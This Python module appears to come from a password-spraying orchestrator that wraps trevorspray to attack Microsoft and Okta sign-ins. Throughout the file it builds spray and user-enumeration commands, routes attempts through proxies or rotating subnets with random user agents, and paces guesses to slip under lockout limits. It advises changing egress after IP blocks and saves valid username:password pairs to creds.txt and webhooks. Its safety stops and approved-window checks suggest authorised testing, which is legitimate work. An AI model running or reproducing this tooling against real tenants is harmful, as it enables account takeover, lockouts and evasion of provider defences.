"""The spray campaign loop: pacing, safety stops, and result bookkeeping."""

from __future__ import annotations

import os
import sys
import time
from pathlib import Path
from typing import Dict, List, Optional, Tuple

from . import classify as C
from .engine import TIMEOUT, ToolProcess
from .inputs import mask
from .ledger import TenantLedger
from .notify import Notifier
from .reports import write_reports
from .schedule import Window, fmt_duration, fmt_ts
from .state import PAUSE_FILE, STOP_FILE, RunState, append_private
from .ui import PlainUI

EXIT_COMPLETE, EXIT_ERROR, EXIT_PAUSED = 0, 1, 2
REVIEW_STREAK_LIMIT = 5
CAMPAIGN_MIN_NEW = 5
CAMPAIGN_GROWTH = 1.5


UI = PlainUI  # backwards-compatible name


MSOL_HOST_V6 = "prdv6a.aadg.msidentity.com"   # what trevorspray's msol module uses with --prefer-ipv6
MSOL_HOST_V4 = "login.microsoft.com"


def proxy_check(proxy: str, target: str = MSOL_HOST_V6, timeout: float = 10.0) -> Tuple[bool, str]:
    """Check the proxy end to end the way trevorspray uses it.

    For socks5 proxies (trevorproxy): SOCKS5 greeting, then CONNECT to the Microsoft
    sign-in host on 443, then close.  No TLS, no HTTP, no sign-in is sent.  A bare
    connect-and-close would make trevorproxy log an "Error in greeting" traceback.
    """
    import socket
    import struct
    import urllib.parse
    parsed = urllib.parse.urlparse(proxy)
    try:
        sock = socket.create_connection((parsed.hostname, parsed.port), timeout=timeout)
    except (OSError, ValueError, TypeError) as exc:
        return False, f"not reachable ({exc})"
    try:
        if not parsed.scheme.startswith("socks5"):
            return True, "listening"
        sock.sendall(b"\x05\x01\x00")                      # SOCKS5, one method: no authentication
        greet = sock.recv(2)
        if greet != b"\x05\x00":
            return False, f"not a SOCKS5 proxy without authentication (greeting reply {greet!r})"
        host = target.encode()
        sock.sendall(b"\x05\x01\x00\x03" + bytes([len(host)]) + host + struct.pack("!H", 443))
        reply = sock.recv(10)
        if len(reply) < 2 or reply[0] != 5:
            return False, f"proxy closed the connection while connecting to {target} (check the trevorproxy pane)"
        if reply[1] != 0:
            return False, f"proxy could not reach {target}:443 (SOCKS error {reply[1]})"
        return True, f"reached {target}:443 through the proxy"
    except OSError as exc:
        return False, f"error talking to the proxy ({exc})"
    finally:
        try:
            sock.close()
        except OSError:
            pass


def proxy_reachable(proxy: str, target: str = MSOL_HOST_V6) -> bool:
    return proxy_check(proxy, target)[0]


def tool_command_base(cfg: Dict) -> Tuple[List[str], Dict[str, str]]:
    if cfg.get("dry_run"):
        pkg_parent = str(Path(__file__).resolve().parent.parent)
        env = {"PYTHONPATH": pkg_parent + os.pathsep + os.environ.get("PYTHONPATH", "")}
        return [sys.executable, "-m", "cloudtempo.simulator"], env
    return [cfg["trevorspray_path"]], {}


def _num(x: float) -> str:
    return f"{x:g}"


def is_okta(cfg: Dict) -> bool:
    return cfg.get("target") == "okta"


def check_host(cfg: Dict) -> str:
    """The sign-in host the proxy check connects to."""
    if is_okta(cfg):
        return cfg["okta_org"]
    return MSOL_HOST_V6 if cfg.get("ipv6", True) else MSOL_HOST_V4


def tool_env(cfg: Dict) -> Dict[str, str]:
    """Environment for trevorspray.  The okta module asks for the org at a prompt unless TREVOR_domain is set."""
    return {"TREVOR_domain": cfg["okta_org"]} if is_okta(cfg) else {}


def network_args(cfg: Dict) -> List[str]:
    args: List[str] = []
    if cfg.get("ipv6", True) and not is_okta(cfg):   # only the msol module has an IPv6 endpoint
        args.append("--prefer-ipv6")
    if cfg.get("subnet"):
        args += ["--subnet", cfg["subnet"], "--interface", cfg["interface"]]
    elif not cfg.get("direct") and cfg.get("proxy"):
        args += ["--proxy", cfg["proxy"]]
    return args


def build_spray_command(cfg: Dict, base: List[str], users_file: str, password_file: str) -> List[str]:
    # -v makes trevorspray log Microsoft's full error text, which is the only way
    # to tell an account lockout from a blocked source IP (both are AADSTS50053).
    cmd = list(base) + [
        "-m", "okta" if is_okta(cfg) else "msol", "-u", users_file, "-p", password_file, "--no-loot", "-v", "--threads", "1",
        "--delay", _num(cfg["delay"]), "--timeout", _num(cfg.get("timeout", 10)),
    ]
    if cfg.get("jitter"):
        cmd += ["--jitter", _num(cfg["jitter"])]
    if cfg.get("random_useragent", True):
        cmd.append("--random-useragent")
    return cmd + network_args(cfg)


def build_enum_command(cfg: Dict, base: List[str], tenant: str, users_file: str) -> List[str]:
    return list(base) + [
        "--recon", tenant, "-u", users_file, "--threads", "1",
        "--delay", _num(cfg.get("validate_delay", 1.0)), "--timeout", _num(cfg.get("timeout", 10)),
    ] + network_args(cfg)


def estimate_seconds(cfg: Dict, n_users: int, n_passwords: int) -> float:
    per_attempt = cfg["delay"] + cfg.get("jitter", 0) / 2 + 0.5
    per_password = n_users * per_attempt
    groups = -(-n_passwords // max(1, cfg["limit"]))
    total = n_passwords * per_password + max(0, groups - 1) * cfg["wait"] * 60
    budget = int(cfg.get("user_budget") or 0)
    if budget and n_passwords > budget:
        # Each user gets ``budget`` passwords per budget window.
        blocks = -(-n_passwords // budget)
        total = max(total, (blocks - 1) * float(cfg.get("budget_window", 24)) * 3600 + budget * per_password)
    return total


class Campaign:
    def __init__(self, state: RunState, ledger: TenantLedger, ui: UI, notifier: Notifier, clock,
                 window: Optional[Window]):
        self.st = state
        self.cfg = state.data["config"]
        self.ledger = ledger
        self.ui = ui
        self.notifier = notifier
        self.clock = clock
        self.window = window
        self.base, self.env = tool_command_base(self.cfg)
        self.env = dict(self.env, **tool_env(self.cfg))
        self.target = self.cfg.get("target", "msol")
        self.interrupted = False
        self.streak = 0
        self.review_streak = 0
        self.lock_baseline = ledger.lockout_count()
        self.new_lockouts = 0
        self.network_failures = 0
        self.workdir = state.dir / ".work"

    # ------------------------------------------------------------------ live status
    def refresh_status(self) -> None:
        st = self.ui.status
        done, total = self.st.progress_counts()
        st.passwords_done, st.password_total = done, total
        st.counters = self.st.data["counters"]
        st.users_left = sum(1 for u in self.st.spray_users() if not self.st.is_excluded(u))

    def eta(self) -> Optional[float]:
        st = self.ui.status
        remaining = st.password_total - st.passwords_done
        if remaining <= 0:
            return None
        partial = (st.users_done / st.users_total) if st.phase == "spraying" and st.users_total else 0.0
        secs = estimate_seconds(self.cfg, st.users_left, remaining) - partial * (
            st.users_left * (float(self.cfg["delay"]) + float(self.cfg.get("jitter", 0)) / 2 + 0.5))
        if st.phase == "waiting" and st.wait_until:
            secs += max(0.0, st.wait_until - self.now())
        return self.now() + max(0.0, secs)

    # ------------------------------------------------------------------ utils
    @property
    def limit(self) -> int:
        return int(self.cfg["limit"])

    @property
    def wait_seconds(self) -> float:
        return float(self.cfg["wait"]) * 60.0

    def now(self) -> float:
        return self.clock.now()

    def save(self) -> None:
        self.st.save(self.now())
        self.ledger.save()

    def event(self, kind: str, message: str, **fields) -> None:
        self.st.event(self.now(), kind, message, **fields)

    def control(self) -> Optional[str]:
        if self.interrupted or (self.st.dir / STOP_FILE).exists():
            return "stop"
        if (self.st.dir / PAUSE_FILE).exists():
            return "pause"
        return None

    def window_open(self) -> bool:
        return self.window is None or self.window.is_open(self.now())

    def _private_file(self, name: str, lines: List[str]) -> Path:
        self.workdir.mkdir(mode=0o700, exist_ok=True)
        path = self.workdir / name
        if path.exists():
            path.unlink()
        for line in lines:
            append_private(path, line)
        return path

    def _clean_workdir(self) -> None:
        if self.workdir.exists():
            for p in self.workdir.iterdir():
                try:
                    p.unlink()
                except OSError:
                    pass

    # ------------------------------------------------------------------ waits
    def wait_until(self, target: float, why: str) -> Optional[str]:
        now = self.now()
        if target <= now:
            return None
        tz = self.window.tz if self.window else None
        # UTC like every other time; the window's own zone alongside, since that's how the window was set.
        local = f", {fmt_ts(target, tz, with_date=False, seconds=False)}" if tz else ""
        msg = f"{why}: waiting {fmt_duration(target - now)} (until {fmt_ts(target, seconds=False)}{local})"
        self.ui.waiting(msg)
        self.ui.status.phase, self.ui.status.wait_until, self.ui.status.wait_reason = "waiting", target, why
        self.event("wait", msg, until=target)
        self.st.data["waiting_until"] = target
        self.st.data["waiting_reason"] = why
        self.save()
        try:
            if self.clock.virtual:
                if self.control() == "stop":
                    return "stop"
                self.clock.sleep(target - now)
                return None
            last = time.monotonic()
            while True:
                now = self.now()
                if now >= target:
                    return None
                if self.control() == "stop":
                    return "stop"
                if time.monotonic() - last >= 300 and not self.ui.live_active:
                    self.ui.info(f"{why}: {fmt_duration(target - now)} remaining")
                    last = time.monotonic()
                self.clock.sleep(min(1.0, target - now))
        finally:
            self.st.data["waiting_until"] = None
            self.st.data["waiting_reason"] = ""
            self.ui.status.phase, self.ui.status.wait_until, self.ui.status.wait_reason = "idle", None, ""

    def wait_for_window(self) -> Optional[str]:
        if self.window is None or self.window.is_open(self.now()):
            return None
        seconds = self.window.seconds_until_open(self.now())
        return self.wait_until(self.now() + seconds, f"Outside approved window ({self.window.describe()})")

    def wait_while_paused(self) -> Optional[str]:
        if not (self.st.dir / PAUSE_FILE).exists():
            return None
        self.ui.warn(f"PAUSE file present in {self.st.dir}; holding. Remove it (cloudtempo unpause) to continue.")
        self.event("operator_pause", "Paused by PAUSE file")
        self.notifier.send("pause", "paused by operator (PAUSE file)")
        self.st.data["status"] = "held"
        self.ui.status.phase = "held"
        self.save()
        last = time.monotonic()
        while (self.st.dir / PAUSE_FILE).exists():
            if self.interrupted or (self.st.dir / STOP_FILE).exists():
                return "stop"
            if time.monotonic() - last >= 300 and not self.ui.live_active:
                self.ui.info("Still paused by PAUSE file")
                last = time.monotonic()
            time.sleep(1.0)
        self.ui.status.phase = "idle"
        self.ui.info("PAUSE file removed; continuing")
        self.event("operator_unpause", "PAUSE file removed")
        self.notifier.send("resume", "continuing after operator pause")
        self.st.data["status"] = "running"
        self.save()
        return None

    def pace_guard(self, users: List[str]) -> Optional[str]:
        """Never exceed ``limit`` attempts per user inside any ``wait`` window, nor
        ``user_budget`` attempts inside any ``budget_window``, counting attempts
        from every run against this tenant on this host."""
        now = self.now()
        budget = int(self.cfg.get("user_budget") or 0)
        if budget:
            window = float(self.cfg.get("budget_window", 24)) * 3600
            times = [self.ledger.ready_at(u, budget, window, now) for u in users]
            ready = max(times)
            if ready > now:
                blocked = sum(1 for t in times if t > now)
                return self.wait_until(
                    ready, f"User budget: {blocked} user(s) already had {budget} attempts in the last "
                           f"{self.cfg.get('budget_window', 24):g} h (this or another run)")
        ready = max(self.ledger.ready_at(u, self.limit, self.wait_seconds, now) for u in users)
        if ready <= now:
            return None
        blocked = sum(1 for u in users if self.ledger.ready_at(u, self.limit, self.wait_seconds, now) > now)
        return self.wait_until(
            ready, f"Pace guard: {blocked} user(s) already reached {self.limit} attempts in the last "
                   f"{self.cfg['wait']:g} min (this or another run)")

    # ------------------------------------------------------------------ main
    def run(self) -> int:
        st = self.st
        st.data["status"] = "running"
        st.data["pause_reason"] = ""
        st.data["pause_detail"] = ""
        st.data["runs"].append({"started": self.now(), "ended": None, "result": None, "pid": os.getpid()})
        self.save()
        self.ui.status.started = self.now()
        self.ui.status.eta = self.eta
        self.refresh_status()
        self.ui.start_live()
        try:
            return self._run()
        finally:
            self.ui.stop_live()
            self._clean_workdir()

    def _run(self) -> int:
        st = self.st
        cfg = self.cfg
        if cfg.get("validate_users") and not (st.data.get("validation") or {}).get("complete"):
            result = self.validate_users()
            if result:
                return self.handle_stop(result)

        while True:
            c = self.control()
            if c == "stop":
                return self.handle_stop(("stop", "operator", "Stop requested (STOP file or signal)"))
            if c == "pause":
                self.wait_while_paused()
                continue

            idx = st.next_password_index()
            if idx is None:
                return self.complete()
            prog = st.data["password_progress"][idx]
            group = st.data["group"]

            if prog["status"] == "pending":
                if not st.eligible(idx, C.RETRYABLE):
                    prog.update(status="done", started=self.now(), finished=self.now(), note="no eligible users")
                    self.save()
                    continue
                if group["used"] >= self.limit:
                    if self.wait_until(group.get("next_at") or self.now(),
                                       f"Pace: {group['used']} password(s) used this group (limit {self.limit})"):
                        continue
                    group["used"] = 0
                    group["next_at"] = None
                if self.wait_for_window():
                    continue
                if self.control():
                    continue
                group["used"] += 1
                prog.update(status="in_progress", started=self.now())
                self.save()

            eligible = st.eligible(idx, C.RETRYABLE)
            if not eligible:
                self.finish_password(idx)
                continue
            if self.pace_guard(eligible) or self.wait_for_window() or self.control():
                continue

            kind, key, detail = self.spray_password(idx, eligible)
            if kind == "done":
                self.finish_password(idx)
            elif kind in ("pause", "window"):
                continue
            elif kind == "tool" and key == "network" and self.network_failures < int(cfg["tool_error_limit"]):
                if self.network_backoff(detail):
                    continue
                return self.handle_stop((kind, key, f"{detail} ({self.network_failures} failures in a row)"))
            else:
                return self.handle_stop((kind, key, detail))

    def network_backoff(self, detail: str) -> bool:
        """Wait and retry after a network error.  Returns False when the retry budget is spent."""
        limit = int(self.cfg["tool_error_limit"])
        while self.network_failures < limit:
            self.network_failures += 1
            delay = float(self.cfg.get("network_retry_wait", 60)) * self.network_failures
            self.ui.warn(f"Network error {self.network_failures}/{limit}: {detail}")
            self.event("network_error", detail, failures=self.network_failures)
            if self.wait_until(self.now() + delay, "Network error backoff"):
                return True  # stop requested; the main loop handles it
            proxy = self.cfg.get("proxy") if not (self.cfg.get("direct") or self.cfg.get("subnet")) else None
            if not proxy or self.cfg.get("dry_run") or proxy_reachable(proxy, check_host(self.cfg)):
                return True
            detail = f"proxy {proxy} still unreachable"
        return False

    def finish_password(self, idx: int) -> None:
        st = self.st
        prog = st.data["password_progress"][idx]
        prog.update(status="done", finished=self.now())
        group = st.data["group"]
        if group["used"] >= self.limit:
            group["next_at"] = self.now() + self.wait_seconds
        done, total = st.progress_counts()
        c = st.data["counters"]
        msg = (f"Password {st.position(idx)}/{total} finished ({done} done) - valid {c['valid']}, "
               f"locked {c['locked']}, review {c['review']}, attempts {c['attempts']}")
        self.ui.info(msg)
        self.ui.status.phase = "idle"
        self.refresh_status()
        self.event("password_done", msg, index=idx)
        self.save()

    # ------------------------------------------------------------------ spraying
    def spray_password(self, idx: int, eligible: List[str]) -> Tuple[str, str, str]:
        st, cfg = self.st, self.cfg
        password = st.passwords[idx]
        users_set = set(eligible)
        users_file = self._private_file(f"users-{idx}.txt", eligible)
        pw_file = self._private_file(f"password-{idx}.txt", [password])
        cmd = build_spray_command(cfg, self.base, str(users_file), str(pw_file))
        shown = " ".join(cmd).replace(str(pw_file), "<password-file>")
        self.ui.spray(f"Password {st.position(idx)}/{st.progress_counts()[1]} {password!r} -> {len(eligible)} user(s)")
        bar = self.ui.status
        bar.phase, bar.password_pos, bar.password_text = "spraying", st.position(idx), password
        bar.users_done, bar.users_total = 0, len(eligible)
        self.refresh_status()
        self.event("password_start", f"Password {idx + 1} started against {len(eligible)} users",
                   index=idx, users=len(eligible))
        st.log("COMMAND " + shown)

        proc = ToolProcess(cmd, self.env)
        state = {"reported": set(), "began": False, "finished": False, "init_failed": "",
                 "tool_error": "", "web_errors": 0, "stop": None, "count": 0, "locks": []}

        def handle(line: str, live: bool) -> None:
            clean = C.strip_ansi(line).strip()
            p = C.parse_spray_line(line, password, users_set, self.target)
            st.log("TOOL " + clean)
            self.ui.raw(clean)
            if p.kind == "lock_detail":
                state["locks"].append(p.detail)
                return
            if p.kind == "result" and p.code == "AADSTS50053":
                kind = state["locks"].pop(0) if state["locks"] else C.LOCK_UNKNOWN
                # Defensive: a different kind still queued means we can't be sure which is which.
                ambiguous = any(k != kind for k in state["locks"])
                C.refine_lock(p, kind, ambiguous)
            if p.kind == "started":
                state["began"] = True
            elif p.kind == "finished":
                state["finished"] = True
            elif p.kind in ("result", "skipped"):
                state["began"] = True
                state["web_errors"] = 0
                if p.user in state["reported"]:
                    return
                state["reported"].add(p.user)
                state["count"] += 1
                self.ui.status.users_done = len(state["reported"])
                stop = self.record(idx, password, p)
                self.refresh_status()
                if stop and not state["stop"]:
                    state["stop"] = stop
                if live and state["count"] % 25 == 0 and not self.ui.live_active:
                    self.ui.info(f"  progress {len(state['reported'])}/{len(eligible)} for password {idx + 1}")
            elif p.kind == "web_error":
                # trevorspray would retry this same user indefinitely, and a retry after a
                # read timeout can count as a second attempt.  Stop it now; the in-flight
                # user is marked uncertain and the run loop decides whether to retry.
                state["web_errors"] += 1
                if live and not state["stop"]:
                    state["stop"] = ("tool", "network", f"network error (proxy down or blocked?): {p.text}")
            elif p.kind == "init_failed":
                state["init_failed"] = p.text
            elif p.kind == "tool_error":
                state["tool_error"] = p.text
            elif p.kind == "lockout_prompt" and not state["stop"]:
                state["stop"] = ("safety", "tool_lockouts", "trevorspray reported multiple lockouts")

        try:
            while state["stop"] is None:
                line = proc.next_line(timeout=0.5)
                if line is None:
                    break
                if line is not TIMEOUT:
                    handle(line, live=True)
                    if state["stop"]:
                        break
                c = self.control()
                if c:
                    state["stop"] = (c, "operator", "STOP requested" if c == "stop" else "PAUSE requested")
                elif not self.window_open():
                    state["stop"] = ("window", "window", "approved time window closed")
                elif line is TIMEOUT and proc.silent_for() > float(cfg["silence_timeout"]):
                    state["stop"] = ("tool", "silence", f"trevorspray produced no output for "
                                                        f"{cfg['silence_timeout']:g}s")
        finally:
            if proc.running():
                proc.stop()
            for line in proc.drain():
                handle(line, live=False)
            rc = proc.wait(timeout=5)
            for f in (users_file, pw_file):
                try:
                    f.unlink()
                except OSError:
                    pass

        missing = [u for u in eligible if u not in state["reported"]]
        stop = state["stop"]
        if missing and state["began"] and not state["init_failed"] and (stop or not state["finished"]):
            # The next user may have been in flight when trevorspray stopped.
            user = missing[0]
            self.record(idx, password, C.Parsed("result", "", user=user, outcome=C.UNCERTAIN, code="",
                                                detail="trevorspray stopped; request may have been sent"))
            self.ui.warn(f"  {user}: attempt may have been in flight; marked uncertain and not retried")
        self.save()

        if stop:
            if stop[0] in ("pause", "window"):
                self.ui.warn(f"Password {idx + 1} interrupted: {stop[2]}; {len(missing)} user(s) remain")
                self.event("interrupted", stop[2], index=idx, remaining=len(missing))
            return stop
        if state["init_failed"]:
            return ("tool", "init", state["init_failed"])
        if missing or rc not in (0, None) and not state["finished"]:
            why = state["tool_error"] or f"trevorspray exited (code {rc}) before reporting {len(missing)} user(s)"
            return ("tool", "exit", why)
        return ("done", "", "")

    def record(self, idx: int, password: str, p: C.Parsed):
        st = self.st
        now = self.now()
        if self.clock.virtual:
            self.clock.advance(float(self.cfg["delay"]))
        user, outcome = p.user, p.outcome
        st.set_pair(user, idx, {"status": outcome, "code": p.code, "detail": p.detail, "ts": now})
        counters = st.data["counters"]
        if outcome != C.UNCERTAIN:  # a real response from the provider: the network path works
            self.network_failures = 0
        if outcome not in C.NOT_AN_ATTEMPT:
            self.ledger.record_attempt(user, now)
            counters["attempts"] += 1
        result = None
        code = f" ({p.code})" if p.code else ""

        if outcome == C.FAILED:
            self.streak = 0
            self.review_streak = 0
        elif outcome == C.VALID:
            self.streak = 0
            self.review_streak = 0
            counters["valid"] += 1
            st.exclude(user, "found", p.detail, now)
            expired = p.code.replace("AADSTS", "") in C.EXPIRED_CODES
            finding = {"user": user, "password": password, "code": p.code, "detail": p.detail, "ts": now,
                       "password_index": idx, "expired": expired}
            st.data["findings"].append(finding)
            st.append("creds.txt", f"{user}:{password}\t{p.code}\t{p.detail}\t{fmt_ts(now)}")
            self.ui.good(f"VALID {user}:{password}{code} {p.detail}")
            self.ui.celebrate(user, password, p.code, p.detail, no_mfa=p.code in ("HTTP200", "OKTA_SUCCESS"))
            self.event("valid", f"Valid credential for {user}", user=user, code=p.code, detail=p.detail)
            secret = password if self.cfg.get("webhook_secrets") else mask(password)
            self.notifier.send("valid", f"VALID credential {user} : {secret}{code} - {p.detail}")
        elif outcome == C.LOCKED:
            counters["locked"] += 1
            st.exclude(user, "locked", p.detail, now)
            st.data["lockouts"].append({"user": user, "password_index": idx, "code": p.code, "ts": now})
            st.append("locked-out.txt", f"{user}\t{p.code}\tpassword #{idx + 1}\t{fmt_ts(now)}")
            if self.ledger.record_lockout(user, now):
                self.new_lockouts += 1
            self.streak += 1
            self.review_streak = 0
            total = self.ledger.lockout_count()
            maxl = int(self.cfg["max_lockouts"])
            self.ui.lock(f"LOCKED {user}{code} - quarantined (back-to-back {self.streak}/{maxl}, "
                        f"tenant total {total})")
            self.event("lockout", f"Lockout reported for {user}", user=user, code=p.code, streak=self.streak)
            self.notifier.send("lockout", f"LOCKOUT reported for {user}{code}; back-to-back {self.streak}/{maxl}")
            if self.streak > maxl:
                result = ("safety", "lockout_streak",
                          f"{self.streak} different users locked back-to-back (--max-lockouts {maxl})")
            elif self.new_lockouts >= CAMPAIGN_MIN_NEW and total > self.lock_baseline * CAMPAIGN_GROWTH:
                result = ("safety", "lockout_growth",
                          f"tenant lockout history grew from {self.lock_baseline} to {total} during this run")
        elif outcome in C.DROP_USER_OUTCOMES:
            counters["invalid"] += 1
            st.exclude(user, outcome, p.detail, now)
            st.append("invalid-users.txt", f"{user}\t{outcome}\t{p.code}")
        elif outcome == C.REVIEW:
            counters["review"] += 1
            self.review_streak += 1
            st.exclude(user, "review", p.detail, now)
            st.append("review.txt", f"{user}:{password}\t{p.code}\t{p.detail}\t{fmt_ts(now)}")
            self.ui.warn(f"REVIEW {user}{code} - {p.detail} (user quarantined)")
            self.event("review", f"Unrecognized response for {user}", user=user, code=p.code, detail=p.detail)
            self.notifier.send("review", f"Unrecognized response for {user}{code} - check review.txt")
            if self.review_streak >= REVIEW_STREAK_LIMIT:
                result = ("safety", "unrecognized",
                          f"{self.review_streak} unrecognized responses in a row - check review.txt")
        elif outcome == C.UNCERTAIN:
            counters["uncertain"] += 1
        elif outcome == C.IP_BLOCKED:
            # Not the account: the provider is refusing this source IP.  Keep the user, retry the
            # pair later, and pause so the operator can change egress.
            who = "Okta" if self.target == "okta" else "Microsoft"
            counters["ip_blocked"] = counters.get("ip_blocked", 0) + 1
            st.append("ip-blocked.txt", f"{user}\tpassword #{idx + 1}\t{fmt_ts(now)}")
            self.ui.warn(f"IP BLOCKED {user}{code} - {who} refused the source IP; user kept, pair will be retried")
            self.event("ip_blocked", f"Source IP blocked while spraying {user}", user=user, code=p.code)
            self.notifier.send("ip_blocked", f"Source IP blocked by {who}{code} while spraying {user}")
            why = ("AADSTS50053, malicious-IP block" if self.target != "okta"
                   else "HTTP 403, probably ThreatInsight or a blocked network zone")
            result = ("safety", "ip_blocked",
                      f"{who} is blocking sign-ins from this source IP ({why}, not an account lockout). "
                      "Change egress before resuming; the pair will be retried")
        elif outcome == C.THROTTLED:
            counters["throttled"] += 1
            who = "Okta" if self.target == "okta" else "Microsoft"
            result = ("safety", "throttled", f"{who} throttling detected{code}: {p.detail}")
        elif outcome == C.TENANT_ERROR:
            result = ("fatal", "tenant", f"{p.code} {p.detail} - check --domain")
        elif outcome == C.SKIPPED_PRIOR:
            counters["skipped_prior"] += 1
            if counters["skipped_prior"] == 1:
                self.ui.warn("trevorspray skipped a pair it already tried on this host "
                             "(~/.trevorspray/tried_logins.txt); recorded as skipped")
        self.save()
        return result

    # ------------------------------------------------------------------ validation
    def validate_users(self) -> Optional[Tuple[str, str, str]]:
        st, cfg = self.st, self.cfg
        method = cfg["validate_users"]
        prior = st.data.get("validation") or {}
        known = set(prior.get("confirmed", [])) | set(prior.get("unconfirmed", []))
        users = [u for u in st.users if u not in known]    # after a user-list change, only the new ones
        users_set = set(users)
        users_file = self._private_file("validate-users.txt", users)
        cmd = build_enum_command(cfg, self.base, st.data["tenant"], str(users_file))
        self.ui.info(f"Validating {len(users)} users with trevorspray enumeration ({method}); no passwords sent")
        self.event("validate_start", f"User validation via {method}", users=len(users))
        st.log("COMMAND " + " ".join(cmd))
        confirmed: Dict[str, bool] = {}
        seen = set()
        proc = ToolProcess(cmd, dict(self.env, TREVOR_userenum_method=method))
        stop = None
        try:
            while True:
                line = proc.next_line(timeout=0.5)
                if line is None:
                    break
                if line is not TIMEOUT:
                    clean = C.strip_ansi(line).strip()
                    st.log("TOOL " + clean)
                    self.ui.raw(clean)
                    p = C.parse_enum_line(line, users_set)
                    if p:
                        seen.add(p.user)
                        confirmed[p.user] = p.outcome == "confirmed"
                if self.control() == "stop":
                    stop = ("stop", "operator", "Stop requested during user validation")
                    break
                if line is TIMEOUT and proc.silent_for() > float(cfg["silence_timeout"]):
                    stop = ("tool", "silence", "user validation produced no output")
                    break
        finally:
            if proc.running():
                proc.stop()
            proc.drain()
            proc.wait(timeout=5)
            users_file.unlink(missing_ok=True)
        if stop:
            return stop
        if len(seen) < len(users):
            return ("tool", "validate", f"user validation reported {len(seen)}/{len(users)} users; "
                                        "check cloudtempo.log")
        good = [u for u in users if confirmed.get(u)]
        bad = [u for u in users if not confirmed.get(u)]
        st.data["validation"] = {"method": method, "complete": True,
                                 "confirmed": list(prior.get("confirmed", [])) + good,
                                 "unconfirmed": list(prior.get("unconfirmed", [])) + bad, "ts": self.now()}
        for u in bad:
            st.append("unconfirmed-users.txt", u)
        msg = f"User validation: {len(good)} confirmed, {len(bad)} unconfirmed (see unconfirmed-users.txt)"
        self.ui.info(msg)
        if method == "onedrive" and bad:
            self.ui.warn("OneDrive only confirms users with a provisioned OneDrive; unconfirmed users "
                         "may still exist and will NOT be sprayed")
        self.event("validate_done", msg, confirmed=len(good), unconfirmed=len(bad))
        self.save()
        if not st.data["validation"]["confirmed"]:
            return ("fatal", "validate", "no users were confirmed; nothing to spray")
        return None

    # ------------------------------------------------------------------ endings
    def _end_run(self, result: str) -> None:
        runs = self.st.data["runs"]
        if runs:
            runs[-1]["ended"] = self.now()
            runs[-1]["result"] = result

    def handle_stop(self, stop: Tuple[str, str, str]) -> int:
        kind, key, detail = stop
        st = self.st
        if kind == "stop":
            status, code = "stopped", EXIT_PAUSED
            self.ui.warn(f"Stopped: {detail}. Resume with: cloudtempo run --resume -o {st.dir}")
            self.notifier.send("stopped", f"stopped by operator: {detail}")
        elif kind == "fatal":
            status, code = "error", EXIT_ERROR
            self.ui.bad(f"Stopped on error: {detail}")
            self.notifier.send("error", f"stopped on error: {detail}")
        else:
            status, code = "paused", EXIT_PAUSED
            label = "SAFETY PAUSE" if kind == "safety" else "TOOL PAUSE"
            self.ui.bad(f"{label}: {detail}")
            self.ui.bad(f"Review before continuing. Resume with: cloudtempo run --resume -o {st.dir}")
            self.notifier.send("paused", f"{label}: {detail}")
        st.data["status"] = status
        st.data["pause_reason"] = key
        st.data["pause_detail"] = detail
        self.event(status, detail, reason=key)
        self._end_run(status)
        self.save()
        write_reports(st)
        return code

    def complete(self) -> int:
        st = self.st
        st.data["status"] = "complete"
        c = st.data["counters"]
        msg = (f"Spray complete: {c['attempts']} attempts, {c['valid']} valid, {c['locked']} locked, "
               f"{c['review']} for review, {c['invalid']} invalid users")
        self.ui.good(msg)
        self.event("complete", msg)
        self.notifier.send("complete", msg)
        self._end_run("complete")
        self.save()
        write_reports(st)
        if st.data["findings"]:
            self.ui.good(f"Credentials: {st.dir / 'creds.txt'}")
        return EXIT_COMPLETE
